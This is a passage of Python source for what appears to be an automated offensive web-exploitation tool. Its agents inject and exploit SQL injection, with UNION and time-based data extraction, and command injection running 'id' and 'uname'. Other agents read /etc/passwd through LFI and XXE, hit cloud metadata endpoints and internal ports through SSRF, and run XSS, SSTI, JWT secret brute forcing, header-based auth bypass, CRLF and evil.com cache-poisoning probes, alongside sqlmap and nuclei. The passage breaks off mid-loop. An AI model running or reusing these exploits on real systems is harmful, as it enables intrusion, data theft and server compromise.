            vn=((j.get("version") or {}).get("number") or "")
            if vn and not wpd.get("version"): wpd["version"]=vn
            for pn,pd in (j.get("plugins") or {}).items():
                pv=((pd.get("version") or {}).get("number") or "")
                if pv:
                    try: wpd.setdefault("plugins",{})[pn]=pv
                    except Exception: pass
            for tn,td in (j.get("themes") or {}).items():
                tv=((td.get("version") or {}).get("number") or "")
                if tv:
                    try: wpd.setdefault("themes",{})[tn]=tv
                    except Exception: pass
            us=list(wpd.get("users") or [])
            for login in (j.get("users") or {}):
                if login and login not in us: us.append(str(login))
            wpd["users"]=us
        except Exception: pass
    def sqlmap(self,bus):
        exe=shutil.which("sqlmap")
        if not exe or os.environ.get("DARKWP_NO_SQLMAP"): return
        pts=[q for q in (bus.points or []) if q.get("url")][:2]
        if not pts: return
        bus.log(C.BOLD+"\n[A*] ToolAgent: sqlmap"+C.W)
        for point in pts:
            try:
                data=point.get("data") or {}
                url=point["url"]
                if (point.get("method","GET") or "GET").upper()=="GET":
                    if data: url=url+("&" if "?" in url else "?")+urlencode(data)
                    cmd=[exe,"-u",url,"--batch","--smart","--level","1","--risk","1","--timeout","10","--threads","2"]
                else:
                    cmd=[exe,"-u",url,"--data",urlencode(data),"--batch","--smart","--level","1","--risk","1","--timeout","10","--threads","2"]
                pr=subprocess.run(cmd,capture_output=True,text=True,timeout=240)
                out=(pr.stdout or "")
                _hit=_sqlmap_hit(out)
                if _hit:
                    bus.add_finding("sqlmap SQLi dogrulandi", "High", url,
                                    _hit[:300], exploited=True,
                                    confidence="kesin", how="sqlmap", category="SQLi")
                    bus.log("  sqlmap: "+ _hit[:150])
            except Exception as e:
                bus.log_error("sqlmap",e)
    def subfinder(self,bus):
        exe=shutil.which("subfinder")
        if not exe: return
        bus.log(C.BOLD+"\n[A*] ToolAgent: subfinder"+C.W)
        try:
            out=subprocess.run([exe,"-d",bus.domain,"-silent"],capture_output=True,text=True,timeout=60).stdout
            subs=set(x.strip() for x in out.splitlines() if x.strip())
            if subs: bus.data["subdomains"]|=subs; bus.log(f"  subfinder: {len(subs)}")
        except Exception as e: bus.log_error("subfinder",e)
    def nuclei(self,bus):
        exe=shutil.which("nuclei")
        if not exe: return
        bus.log(C.BOLD+"\n[A*] ToolAgent: nuclei"+C.W)
        try:
            p=subprocess.run([exe,"-u",bus.target,"-silent","-json","-timeout","5","-retries","1"],capture_output=True,text=True,timeout=150)
            for line in p.stdout.splitlines():
                try:
                    j=json.loads(line); info=j.get("info",{})
                    bus.add_finding("nuclei: "+info.get("name","?"),(info.get("severity","low") or "low").capitalize(),
                                    j.get("matched-at",bus.target),j.get("template-id",""),exploited=True,confidence="kesin",
                                    how="nuclei "+j.get("template-id",""),category="CVE")
                except Exception: pass
        except Exception as e: bus.log_error("nuclei",e)

class SubdomainAgent(Agent):
    name="SubdomainAgent"
    def discover(self,bus,http):
        subs=[s for s in bus.data.get("subdomains",set()) if s!=bus.domain][:15]
        if not subs: return
        bus.log(C.BOLD+"\n[A3] SubdomainAgent"+C.W)
        scheme="https" if bus.target.startswith("https") else "http"
        for sub in subs:
            base=f"{scheme}://{sub}"
            for p in ("/.env","/.git/HEAD","/actuator/env","/phpinfo.php"):
                bus.add_candidate({"type":"file","url":urljoin(base+"/",p.lstrip("/")),"path":p,"score":6,"speculative":True})

class TemplateAgent(Agent):
    name="TemplateAgent"; handles=["template"]
    def load(self):
        tpls=list(EMBEDDED_TEMPLATES)
        for path in glob.glob("templates/*.json"):
            try:
                with open(path,encoding="utf-8") as f: tpls.append(json.load(f))
            except Exception: pass
        if ensure_pkg("yaml","pyyaml",timeout=60):
            try:
                import yaml
                for path in glob.glob("templates/*.yaml")+glob.glob("templates/*.yml"):
                    try:
                        with open(path,encoding="utf-8") as f:
                            y=yaml.safe_load(f)
                            if isinstance(y,list): tpls+=y
                            elif isinstance(y,dict): tpls.append(y)
                    except Exception: pass
            except Exception: pass
        return tpls
    def discover(self,bus,http):
        bus.log(C.BOLD+"\n[A4] TemplateAgent"+C.W)
        for t in self.load(): bus.add_candidate({"type":"template","tpl":t,"url":bus.target,"score":9})
    def _match(self,r,m):
        if not r: return False
        if "status" in m and r.status_code not in m["status"]: return False
        if "contains" in m and not all(c in r.text for c in m["contains"]): return False
        if "not_contains" in m and any(c in r.text for c in m["not_contains"]): return False
        if "regex" in m and not re.search(m["regex"],r.text,re.I): return False
        return True
    def exploit(self,cand,bus,http):
        tpl=cand["tpl"]
        for req in tpl.get("requests",[]):
            url=urljoin(bus.target.split("?")[0].split("#")[0]+"/",req["path"].lstrip("/"))
            r=http.request(url,req["method"],data=req.get("data"),headers=req.get("headers"))
            if self._match(r,req.get("match",{})):
                bus.add_finding("Sablon: "+tpl.get("name","?"),tpl.get("severity","Low"),url,tpl.get("category",""),clean(r.text)[:140],exploited=True,confidence="kesin",
                                category="CVE",how=("curl -sk "+url) if req["method"]=="GET" else ("curl -sk -X POST "+url+" -d "+repr(req.get("data"))))
                return True
        return False

class SQLiAgent(Agent):
    name="SQLiAgent"; handles=["sqli"]
    def discover(self,bus,http):
        bus.log(C.BOLD+"\n[A5] SQLiAgent"+C.W)
        for point in bus.points[:bus.max_points]:
            if bus.stopping(): break
            for param in list(point["data"].keys()):
                if bus.stopping(): break
                r,used=inject_waf(http,point,param,"'",bus)
                if r and is_sql_error(r.text):
                    bus.add_candidate({"type":"sqli","url":point["url"],"method":point["method"],"data":point["data"],
                        "param":param,"tech":"error","score":10,"payload":used,"evidence":clean(r.text)[:100]}); continue
                bt=baseline_time(http,bus,point,param); hit=None
                with _NoJitter(bus):
                    for tmpl,db in SQL_TIME:
                        pl=tmpl.format(t=2); t0=time.time(); rr=inject(http,point,param,pl); el=time.time()-t0
                        if rr and el-bt>1.6: hit=(db,tmpl); break
                if hit:
                    bus.add_candidate({"type":"sqli","url":point["url"],"method":point["method"],"data":point["data"],
                        "param":param,"tech":"time","db":hit[0],"tmpl":hit[1],"score":10}); continue
                orig=point["data"][param]
                rt=inject(http,point,param,orig+"' AND '1'='1"); rf=inject(http,point,param,orig+"' AND '1'='2")
                if rt and rf and ratio(rt.text,rf.text)<0.90:
                    bus.add_candidate({"type":"sqli","url":point["url"],"method":point["method"],"data":point["data"],"param":param,"tech":"boolean","score":8})
    def _cols(self,http,point,param):
        last=0
        for i in range(1,15):
            r=inject(http,point,param,f"1' ORDER BY {i}-- -")
            if not r: break
            if is_sql_error(r.text): return i-1
            last=i
        return last if 0<last<15 else 0
    def _union(self,http,point,param):
        try:
            cols=self._cols(http,point,param)
            if not cols: return ""
            marks=",".join(str(111*(i+1)) for i in range(cols))
            r=inject(http,point,param,"1' UNION SELECT "+marks+"-- -")
            if not r: return ""
            vis=next((i for i in range(cols) if str(111*(i+1)) in r.text),None)
            if vis is None: return ""
            sel=["concat(0x7e7e,version(),0x3a,database(),0x3a,user(),0x7e7e)" if i==vis else "NULL" for i in range(cols)]
            r=inject(http,point,param,"1' UNION SELECT "+",".join(sel)+"-- -")
            if r:
                m=re.search(r"~~([^~]{1,200})~~",r.text)
                if m: return m.group(1)
        except Exception: pass
        return ""
    def _time(self,http,point,param,tmpl,expr=None,maxlen=8):
        if expr is None:
            if "pg_sleep" in tmpl: expr="current_database()"
            elif "WAITFOR" in tmpl: expr="DB_NAME()"
            else: expr="database()"
        out=""
        with _NoJitter(http.bus):
            try:
                pg="pg_sleep" in tmpl; ms="WAITFOR" in tmpl
                for pos in range(1,maxlen+1):
                    lo,hi=32,126
                    while lo<hi:
                        mid=(lo+hi)//2
                        if pg: pl=f"1' AND (SELECT 1 FROM (SELECT pg_sleep(1)) x WHERE ASCII(SUBSTRING(({expr}),{pos},1))>{mid}) IS NOT NULL-- -"
                        elif ms: pl=f"1'; IF ASCII(SUBSTRING(({expr}),{pos},1))>{mid} WAITFOR DELAY '0:0:1'-- -"
                        else: pl="1' AND IF(ASCII(SUBSTRING((%s),%d,1))>%d,SLEEP(1),0)-- -"%(expr,pos,mid)
                        t0=time.time(); inject(http,point,param,pl); el=time.time()-t0
                        if el>0.8: lo=mid+1
                        else: hi=mid
                    if lo<=32 or lo>126: break
                    ch=chr(lo); out+=ch
                    if ch==" ": break
            except Exception: pass
        return out
    def exploit(self,cand,bus,http):
        point={"url":cand["url"],"method":cand["method"],"data":cand["data"]}; param=cand["param"]
        if cand["tech"]=="error":
            data=cand.get("evidence","SQL hatasi") if (cand.get("payload") and cand["payload"]!="'") else self._union(http,point,param)
            bus.add_finding("SQL Injection (error+UNION)","High",cand["url"],f"param={param}",data or cand.get("evidence","SQL hatasi"),exploited=True,confidence="kesin",
                            how=("Sizdirilan: "+data+" | " if data else "")+bus.curl(point,param,cand.get("payload","'")),category="SQLi"); return True
        if cand["tech"]=="time":
            data=self._time(http,point,param,cand.get("tmpl","")); pl=cand.get("tmpl","").format(t=3)
            bus.add_finding(f"SQL Injection (time {cand.get('db','')})","High",cand["url"],f"param={param}",("Sizdirilan: "+data) if data else "gecikme",
                            exploited=True,confidence="olası",how=bus.curl(point,param,pl),category="SQLi"); return True
        orig=cand["data"][param]; rt=inject(http,point,param,orig+"' AND '1'='1"); rf=inject(http,point,param,orig+"' AND '1'='2")
        if rt and rf and ratio(rt.text,rf.text)<0.90:
            bus.add_finding("SQL Injection (boolean-blind)","Medium",cand["url"],f"param={param}","fark",exploited=True,confidence="olası",
                            how=bus.curl(point,param,orig+"' AND '1'='2"),category="SQLi"); return True
        return False

class CMdiAgent(Agent):
    name="CMdiAgent"; handles=["cmdi"]
    HINTS=("cmd","exec","command","ping","host","ip","q","query","name","action","run","sys","shell")
    def discover(self,bus,http):
        bus.log(C.BOLD+"\n[A6] CMdiAgent"+C.W)
        for point in bus.points[:bus.max_points]:
            if bus.stopping(): break
            for param in list(point["data"].keys()):
                if bus.stopping(): break
                if not any(h in param.lower() for h in self.HINTS): continue
                for pl in [";id;#","|id"]:
                    r=inject(http,point,param,pl)
                    if r and re.search(r"uid=\d+\(",r.text):
                        bus.add_candidate({"type":"cmdi","url":point["url"],"method":point["method"],"data":point["data"],"param":param,"score":10,"payload":pl}); break
                else:
                    bt=baseline_time(http,bus,point,param)
                    with _NoJitter(bus):
                        t0=time.time(); r=inject(http,point,param,"; sleep 2; #"); el=time.time()-t0
                    if r and el-bt>1.6: bus.add_candidate({"type":"cmdi","url":point["url"],"method":point["method"],"data":point["data"],"param":param,"score":9,"payload":"; sleep 3; #"})
    def exploit(self,cand,bus,http):
        point={"url":cand["url"],"method":cand["method"],"data":cand["data"]}; param=cand["param"]
        for pl in [cand.get("payload",";id;#"),";id;#","|id","$(id)"]:
            r=inject(http,point,param,pl)
            if r and re.search(r"uid=\d+\(",r.text):
                m=re.search(r"(uid=\d+\([^)]*\)[^\n<]{0,60})",r.text); ev=clean(m.group(1)) if m else "uid"
                u=inject(http,point,param,";uname -a;#"); extra=""
                if u:
                    mm=re.search(r"(Linux [^\n<]{0,80})",u.text)
                    if mm: extra=" | "+clean(mm.group(1))
                bus.add_finding("Command Injection (RCE)","Critical",cand["url"],f"param={param}",ev+extra,exploited=True,confidence="kesin",
                                how=bus.curl(point,param,pl),category="RCE"); return True
        return False

class LFIAgent(Agent):
    name="LFIAgent"; handles=["lfi"]
    HINTS=("file","page","path","include","lang","doc","view","template","dir","load","read")
    def discover(self,bus,http):
        bus.log(C.BOLD+"\n[A7] LFIAgent"+C.W)
        for point in bus.points[:bus.max_points]:
            if bus.stopping(): break
            for param in list(point["data"].keys()):
                if bus.stopping(): break
                if not any(h in param.lower() for h in self.HINTS): continue
                r=inject(http,point,param,"../../../../etc/passwd")
                if r and "root:x:0:0:" in r.text:
                    bus.add_candidate({"type":"lfi","url":point["url"],"method":point["method"],"data":point["data"],"param":param,"score":9})
    def exploit(self,cand,bus,http):
        point={"url":cand["url"],"method":cand["method"],"data":cand["data"]}; param=cand["param"]
        for pl in ["../../../../etc/passwd","....//....//....//etc/passwd","/etc/passwd"]:
            r=inject(http,point,param,pl)
            if r and "root:x:0:0:" in r.text:
                m=re.search(r"(root:x:0:0:[^\n<]{0,120})",r.text); ev=clean(m.group(1)) if m else "passwd"; extra=""
                en=inject(http,point,param,"../../../../proc/self/environ")
                if en and "PATH=" in en.text: extra=" | /proc/self/environ"
                pf=inject(http,point,param,"php://filter/convert.base64-encode/resource=/etc/passwd")
                if pf:
                    mm=re.search(r"[A-Za-z0-9+/]{40,}={0,2}",pf.text)
                    if mm:
                        try:
                            if "root:x:0:0:" in base64.b64decode(mm.group(0)+"==").decode("utf-8","ignore"): extra+=" | php://filter"
                        except Exception: pass
                bus.data["lfi_hits"].append({"point":point,"param":param})
                bus.add_finding("Local File Inclusion","High",cand["url"],f"param={param}",ev+extra,exploited=True,confidence="kesin",
                                how=bus.curl(point,param,pl),category="LFI"); return True
        return False

class SSRFAgent(Agent):
    name="SSRFAgent"; handles=["ssrf"]
    HINTS=("url","uri","link","src","dest","redirect","host","site","callback","feed","proxy","img","image","domain","api")
    def discover(self,bus,http):
        bus.log(C.BOLD+"\n[A8] SSRFAgent"+C.W)
        clouds=[("http://169.254.169.254/latest/meta-data/","ami-id"),("http://169.254.169.254/latest/meta-data/","instance-id"),
                ("http://metadata.google.internal/computeMetadata/v1/","project-id")]
        oob_sent=0
        for point in bus.points[:bus.max_points]:
            if bus.stopping(): break
            for param in list(point["data"].keys()):
                if bus.stopping(): break
                if not any(h in param.lower() for h in self.HINTS): continue
                matched=False
                for tgt,marker in clouds:
                    r=inject(http,point,param,tgt)
                    if r and marker in r.text:
                        bus.add_candidate({"type":"ssrf","url":point["url"],"method":point["method"],"data":point["data"],"param":param,"marker":marker,"tgt":tgt,"score":9})
                        matched=True; break
                if not matched and bus.oob.base and oob_sent<6:
                    tok=bus.oob.token(); u=bus.oob.url(tok)
                    bus.data["oob_pending"].append({"token":tok,"type":"ssrf","url":point["url"],"how":"Blind SSRF","label":"SSRF (blind/OOB)"})
                    inject(http,point,param,u,allow_redirects=False); oob_sent+=1
    def exploit(self,cand,bus,http):
        point={"url":cand["url"],"method":cand["method"],"data":cand["data"]}; param=cand["param"]
        r=inject(http,point,param,cand["tgt"])
        if r and cand["marker"] in r.text:
            base=inject(http,point,param,"http://127.0.0.1:1/"); found=[]
            for port in (80,443,8080,3306,6379,22):
                rr=inject(http,point,param,f"http://127.0.0.1:{port}/")
                if rr and base and abs(len(rr.text)-len(base.text))>30: found.append(port)
            extra=(" | ic portlar: "+", ".join(map(str,found))) if found else ""
            bus.add_finding("SSRF (cloud metadata)","High",cand["url"],f"param={param}",cand["marker"]+" sizdi"+extra,exploited=True,confidence="kesin",
                            how=bus.curl(point,param,cand["tgt"]),category="SSRF"); return True
        return False

class RedirectAgent(Agent):
    name="RedirectAgent"; handles=["redirect"]
    HINTS=("redirect","url","next","return","returnurl","dest","go","out","link","to","target","continue")
    def discover(self,bus,http):
        bus.log(C.BOLD+"\n[A9] RedirectAgent"+C.W)
        for point in bus.points[:bus.max_points]:
            if bus.stopping(): break
            for param in list(point["data"].keys()):
                if bus.stopping(): break
                if not any(h in param.lower() for h in self.HINTS): continue
                data=dict(point["data"]); data[param]="https://evil.com"
                r=http.request(point["url"],"GET",params=data,allow_redirects=False) if point["method"].upper()=="GET" else http.request(point["url"],"POST",data=data,allow_redirects=False)
                if r and 300<=r.status_code<400 and "evil.com" in r.headers.get("location",""):
                    bus.add_candidate({"type":"redirect","url":point["url"],"method":point["method"],"data":point["data"],"param":param,"score":5})
    def exploit(self,cand,bus,http):
        point={"url":cand["url"],"method":cand["method"],"data":cand["data"]}; param=cand["param"]
        data=dict(point["data"]); data[param]="https://evil.com"
        r=http.request(point["url"],"GET",params=data,allow_redirects=False) if point["method"].upper()=="GET" else http.request(point["url"],"POST",data=data,allow_redirects=False)
        if r and 300<=r.status_code<400 and "evil.com" in r.headers.get("location",""):
            bus.add_finding("Open Redirect","Medium",cand["url"],f"param={param}","Location: "+r.headers.get("location",""),exploited=True,confidence="kesin",
                            how=bus.curl(point,param,"https://evil.com"),category="Redirect"); return True
        return False

class XSSAgent(Agent):
    name="XSSAgent"; handles=["xss"]
    PAYLOADS=['darkwpXSS"><svg/onload=alert(1)>',"darkwpXSS'><script>alert(1)</script>"]
    def discover(self,bus,http):
        bus.log(C.BOLD+"\n[A10] XSSAgent"+C.W)
        for point in bus.points[:bus.max_points]:
            if bus.stopping(): break
            for param in list(point["data"].keys()):
                if bus.stopping(): break
                for pl in self.PAYLOADS:
                    r,used=inject_waf(http,point,param,pl,bus)
                    if r and pl in r.text:
                        bus.add_candidate({"type":"xss","url":point["url"],"method":point["method"],"data":point["data"],"param":param,"payload":used,"score":6}); break
    def exploit(self,cand,bus,http):
        point={"url":cand["url"],"method":cand["method"],"data":cand["data"]}; param=cand["param"]; pl=cand["payload"]
        r=inject(http,point,param,pl)
        if r and pl in r.text:
            bus.add_finding("Reflected XSS","Medium",cand["url"],f"param={param}","payload escape edilmeden dondu",exploited=True,confidence="kesin",
                            how=bus.curl(point,param,pl),category="XSS"); return True
        return False

class DOMXSSAgent(Agent):
    name="DOMXSSAgent"; handles=["domxss"]
    PAY='"><img src=x onerror="window.__dwp_xss=1">'
    def discover(self,bus,http):
        if not bus.browser or not bus.browser.kind: return
        bus.log(C.BOLD+f"\n[A11] DOMXSSAgent ({bus.browser.kind})"+C.W)
        for point in bus.points[:6]:
            if bus.stopping(): break
            for param in list(point["data"].keys())[:3]:
                if bus.stopping(): break
                data=dict(point["data"]); data[param]=self.PAY; url=point["url"]+"?"+urlencode(data)
                res=bus.browser.check_marker(url)
                if res: bus.add_candidate({"type":"domxss","url":point["url"],"param":param,"payload_url":url,"how":res,"score":8})
    def exploit(self,cand,bus,http):
        if not bus.browser or not bus.browser.kind: return False
        res=bus.browser.check_marker(cand["payload_url"])
        if res:
            bus.add_finding("DOM XSS","High",cand["url"],f"param={cand['param']} ({cand['how']})","HEADLESS "+res,exploited=True,confidence="kesin",
                            how=cand["payload_url"],category="XSS"); return True
        return False

class StoredXSSAgent(Agent):
    name="StoredXSSAgent"; handles=["storedxss"]
    PAY='darkwpSTORED"><img src=x onerror=window.__dwp_st=1>'
    def discover(self,bus,http):
        posts=[p for p in bus.points if p["method"].upper()=="POST"][:5]
        if not posts: return
        bus.log(C.BOLD+"\n[A12] StoredXSSAgent"+C.W)
        for p in posts:
            if bus.stopping(): break
            d=dict(p["data"])
            for k in list(d.keys())[:2]:
                dd=dict(d); dd[k]=self.PAY; http.request(p["url"],"POST",data=dd)
        for u in [bus.target]+sorted(bus.links)[:4]:
            r=http.request(u)
            if r and self.PAY in r.text: bus.add_candidate({"type":"storedxss","url":u,"score":7}); return
    def exploit(self,cand,bus,http):
        r=http.request(cand["url"])
        if r and self.PAY in r.text:
            bus.add_finding("Stored XSS (olasi)","High",cand["url"],"form uzerinden kalici yansidi",self.PAY[:60],exploited=True,confidence="olası",
                            how="form submit + tekrar GET",category="XSS"); return True
        return False

class SSTIAgent(Agent):
    name="SSTIAgent"; handles=["ssti"]
    PAY=["{{7186*2}}","${7186*2}","<%= 7186*2 %>","#{7186*2}"]
    def discover(self,bus,http):
        bus.log(C.BOLD+"\n[A13] SSTIAgent"+C.W)
        for point in bus.points[:bus.max_points]:
            if bus.stopping(): break
            for param in list(point["data"].keys()):
                if bus.stopping(): break
                for pl in self.PAY:
                    r=inject(http,point,param,pl)
                    if r and "14372" in r.text: bus.add_candidate({"type":"ssti","url":point["url"],"method":point["method"],"data":point["data"],"param":param,"score":9}); break
    def exploit(self,cand,bus,http):
        point={"url":cand["url"],"method":cand["method"],"data":cand["data"]}; param=cand["param"]
        for pl in self.PAY+["{{7*'7'}}"]:
            r=inject(http,point,param,pl)
            if r and ("14372" in r.text or "7777777" in r.text):
                bus.add_finding("SSTI","High",cand["url"],f"param={param}",pl+" -> degerlendirildi",exploited=True,confidence="kesin",
                                how=bus.curl(point,param,pl),category="SSTI"); return True
        return False

class XXEAgent(Agent):
    name="XXEAgent"; handles=["xxe"]
    PAY='<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>'
    def discover(self,bus,http):
        bus.log(C.BOLD+"\n[A14] XXEAgent"+C.W)
        eps=set([bus.target])
        for p in bus.points:
            if p["method"].upper()=="POST": eps.add(p["url"])
        for url in list(eps)[:6]:
            if bus.stopping(): break
            r=http.request(url,"POST",data=self.PAY,headers={"Content-Type":"application/xml"})
            if r and "root:x:0:0:" in r.text: bus.add_candidate({"type":"xxe","url":url,"score":9})
    def exploit(self,cand,bus,http):
        r=http.request(cand["url"],"POST",data=self.PAY,headers={"Content-Type":"application/xml"})
        if r and "root:x:0:0:" in r.text:
            bus.add_finding("XXE","High",cand["url"],"XML external entity","file:///etc/passwd okundu",exploited=True,confidence="kesin",
                            how="POST XML",category="XXE"); return True
        return False

class NoSQLAgent(Agent):
    name="NoSQLAgent"; handles=["nosqli"]
    def discover(self,bus,http):
        bus.log(C.BOLD+"\n[A15] NoSQLAgent"+C.W)
        for point in bus.points[:bus.max_points]:
            if bus.stopping(): break
            for param in list(point["data"].keys()):
                if bus.stopping(): break
                for pl in ["'","\"","{\"$ne\":null}"]:
                    r=inject(http,point,param,pl)
                    if r and any(e in r.text.lower() for e in MONGO_ERRS):
                        bus.add_candidate({"type":"nosqli","url":point["url"],"method":point["method"],"data":point["data"],"param":param,"payload":pl,"score":7}); return
    def exploit(self,cand,bus,http):
        point={"url":cand["url"],"method":cand["method"],"data":cand["data"]}; param=cand["param"]
        r=inject(http,point,param,cand["payload"])
        if r and any(e in r.text.lower() for e in MONGO_ERRS):
            bus.add_finding("NoSQL Injection","Medium",cand["url"],f"param={param}","Mongo hatasi",exploited=True,confidence="olası",
                            how=bus.curl(point,param,cand["payload"]),category="NoSQL"); return True
        return False

class IDORAgent(Agent):
    name="IDORAgent"; handles=["idor"]
    def discover(self,bus,http):
        bus.log(C.BOLD+"\n[A16] IDORAgent"+C.W)
        for point in bus.points[:bus.max_points]:
            if bus.stopping(): break
            for param,val in list(point["data"].items()):
                if bus.stopping(): break
                if str(val).isdigit():
                    d1=dict(point["data"]); d1[param]=str(int(val)+1)
                    r1=http.request(point["url"],"GET",params=d1) if point["method"].upper()=="GET" else http.request(point["url"],"POST",data=d1)
                    if r1 and r1.status_code==200:
                        bus.add_candidate({"type":"idor","url":point["url"],"method":point["method"],"data":point["data"],"param":param,"alt":str(int(val)+1),"score":5})
    def exploit(self,cand,bus,http):
        point={"url":cand["url"],"method":cand["method"],"data":cand["data"]}; param=cand["param"]
        base=inject(http,point,param,cand["data"][param]); alt=inject(http,point,param,cand["alt"])
        if base and alt and alt.status_code==200 and ratio(base.text,alt.text)<0.9:
            bus.add_finding("IDOR (olasi)","Medium",cand["url"],f"param={param} {cand['data'][param]}->{cand['alt']}","Farkli nesne",exploited=True,confidence="olası",
                            how=bus.curl(point,param,cand["alt"]),category="IDOR"); return True
        return False

class JWTAgent(Agent):
    name="JWTAgent"; handles=["jwt"]
    def discover(self,bus,http):
        bus.log(C.BOLD+"\n[A17] JWTAgent"+C.W)
        toks=set()
        for u in [bus.target]+list(bus.links)[:5]:
            r=http.request(u)
            if r:
                toks|=set(re.findall(r"eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*",r.text))
                for v in r.headers.values(): toks|=set(re.findall(r"eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*",v))
        for t in toks: bus.add_candidate({"type":"jwt","url":bus.target,"token":t,"score":6})
    def exploit(self,cand,bus,http):
        parts=cand["token"].split("."); hdr=b64d(parts[0]); pay=b64d(parts[1]) if len(parts)>1 else ""
        si=(parts[0]+"."+parts[1]).encode() if len(parts)>1 else b""; sig=parts[2] if len(parts)>2 else ""; sec=None
        for s in JWT_SECRETS:
            for alg in ("sha256","sha1","sha384","sha512"):
                try:
                    if base64.urlsafe_b64encode(hmac.new(s.encode(),si,getattr(hashlib,alg)).digest()).rstrip(b"=").decode()==sig: sec=s; break
                except Exception: pass
            if sec: break
        ev=f"header={hdr[:70]} payload={pay[:70]}"
        if sec: bus.add_finding("JWT zayif secret","High",cand["url"],f"secret={sec}",ev,exploited=True,confidence="kesin",how="HMAC brute",category="JWT")
        else:
            alg_hdr=""
            try: alg_hdr=json.loads(hdr).get("alg","")
            except Exception: pass
            bus.add_finding("JWT bulundu (analiz)","Low",cand["url"],"alg="+alg_hdr+" token="+cand["token"][:24],ev,exploited=False,how="decode",category="JWT")
        return bool(sec)

class AuthBypassAgent(Agent):
    name="AuthBypassAgent"; handles=["authbypass"]
    PROBE=["/admin","/administrator","/dashboard","/panel","/manager","/console"]
    def discover(self,bus,http):
        bus.log(C.BOLD+"\n[A18] AuthBypassAgent"+C.W)
        for p in self.PROBE:
            url=urljoin(bus.target.split("?")[0].split("#")[0]+"/",p.lstrip("/")); base=http.request(url,allow_redirects=False)
            if base and base.status_code in (401,403):
                for h in ({"X-Forwarded-For":"127.0.0.1"},{"X-Original-URL":"/"},{"X-Rewrite-URL":"/"},{"X-Forwarded-Host":"localhost"}):
                    r=http.request(url,headers=h,allow_redirects=False)
                    if r and r.status_code==200: bus.add_candidate({"type":"authbypass","url":url,"header":h,"score":7}); break
    def exploit(self,cand,bus,http):
        r=http.request(cand["url"],headers=cand["header"],allow_redirects=False)
        if r and r.status_code==200:
            bus.add_finding("Auth Bypass (header)","High",cand["url"],str(cand["header"]),"403->200",exploited=True,confidence="kesin",
                            how="Header ile erisim",category="Auth"); return True
        return False

class TakeoverAgent(Agent):
    name="TakeoverAgent"; handles=["takeover"]
    def discover(self,bus,http):
        subs=[s for s in bus.data.get("subdomains",set()) if s!=bus.domain][:15]
        if not subs: return
        bus.log(C.BOLD+"\n[A19] TakeoverAgent"+C.W)
        for sub in subs:
            cns=get_cnames(sub); cname_hit=any(cn in " ".join(cns).lower() for cn in TAKEOVER_CNAMES)
            for scheme in ("http","https"):
                r=http.request(f"{scheme}://{sub}")
                if r and (any(sig in r.text.lower() for sig in TAKEOVER_SIGNS) or cname_hit):
                    bus.add_candidate({"type":"takeover","url":f"{scheme}://{sub}","sub":sub,"cnames":cns,"cname_hit":cname_hit,"score":9}); break
    def exploit(self,cand,bus,http):
        r=http.request(cand["url"]); sign=bool(r and any(sig in r.text.lower() for sig in TAKEOVER_SIGNS))
        if sign or cand.get("cname_hit"):
            ev=("imza" if sign else "")+(" CNAME="+",".join(cand.get("cnames",[]) or []) if cand.get("cnames") else "")
            bus.add_finding("Subdomain Takeover","High",cand["url"],cand["sub"],ev.strip(),exploited=sign,confidence=("kesin" if sign else "olası"),
                            how="dangling CNAME",category="Takeover"); return bool(sign)
        return False

class CRLFAgent(Agent):
    name="CRLFAgent"; handles=["crlf"]
    def _qs(self,data,param):
        raw=dict(data); raw[param]="darkwp%0d%0aX-Injected:%20yes"
        return "&".join(f"{k}={quote(str(v),safe='%')}" for k,v in raw.items())
    def discover(self,bus,http):
        bus.log(C.BOLD+"\n[A20] CRLFAgent"+C.W)
        for point in bus.points[:bus.max_points]:
            if bus.stopping(): break
            if point["method"].upper()!="GET": continue
            for param in list(point["data"].keys()):
                if bus.stopping(): break
                r=http.request(point["url"]+"?"+self._qs(point["data"],param))
                if r and r.headers.get("x-injected"):
                    bus.add_candidate({"type":"crlf","url":point["url"],"method":point["method"],"data":point["data"],"param":param,"score":6}); return
    def exploit(self,cand,bus,http):
        point={"url":cand["url"],"method":cand["method"],"data":cand["data"]}; param=cand["param"]
        r=http.request(point["url"]+"?"+self._qs(point["data"],param))
        if r and r.headers.get("x-injected"):
            bus.add_finding("CRLF Injection","Medium",cand["url"],f"param={param}","X-Injected header",exploited=True,confidence="kesin",
                            how="%0d%0a payload",category="CRLF"); return True
        return False

class CachePoisonAgent(Agent):
    name="CachePoisonAgent"; handles=["cachepoison"]
    def discover(self,bus,http):
        bus.log(C.BOLD+"\n[A21] CachePoisonAgent"+C.W)
        r=http.request(bus.target,headers={"X-Forwarded-Host":"evil.com","X-Forwarded-Scheme":"http"})
        if r and "evil.com" in r.text: bus.add_candidate({"type":"cachepoison","url":bus.target,"score":6})
    def exploit(self,cand,bus,http):
        r=http.request(cand["url"],headers={"X-Forwarded-Host":"evil.com","X-Forwarded-Scheme":"http"})
        if not r or "evil.com" not in r.text: return False
        r2=http.request(cand["url"]); cached=bool(r2 and "evil.com" in r2.text)
        bus.add_finding("Web Cache Poisoning"+("" if cached else " (yansima)"),"Medium" if cached else "Low",cand["url"],
                        "X-Forwarded-Host yansidi"+(" (ONBELLEK DOGRULANDI)" if cached else " (onbellek dogrulanamadi)"),"unkeyed header",
                        exploited=cached,confidence=("kesin" if cached else "olası"),how="X-Forwarded-Host: evil.com",category="Cache")
        return cached

class FileAgent(Agent):
    name="FileAgent"; handles=["file"]
    def discover(self,bus,http):
        bus.log(C.BOLD+"\n[A22] FileAgent"+C.W)
        rnd=http.request(urljoin(bus.target.split("?")[0].split("#")[0]+"/","darkwp_nonexistent_9f3k"),allow_redirects=False); rl=len(rnd.text) if rnd else 0
        bus.data["soft404_len"]=rl
        wl=load_wordlist()
        def chk(p):
            if STOP_EVENT.is_set(): return None
            if bus.deadline and time.time()>bus.deadline: return None
            url=urljoin(bus.target.split("?")[0].split("#")[0]+"/",p.lstrip("/")); r=http.request(url,allow_redirects=False)
            if r and r.status_code==200 and not (rl>0 and abs(len(r.text)-rl)<25): return (p,url)
            return None
        CHUNK=max(bus.threads*4,20)
        with ThreadPoolExecutor(max_workers=bus.threads) as ex:
            for i0 in range(0,len(wl),CHUNK):
                if STOP_EVENT.is_set(): break
                if bus.deadline and time.time()>bus.deadline: break
                batch=wl[i0:i0+CHUNK]
                for fu in as_completed([ex.submit(chk,p) for p in batch]):
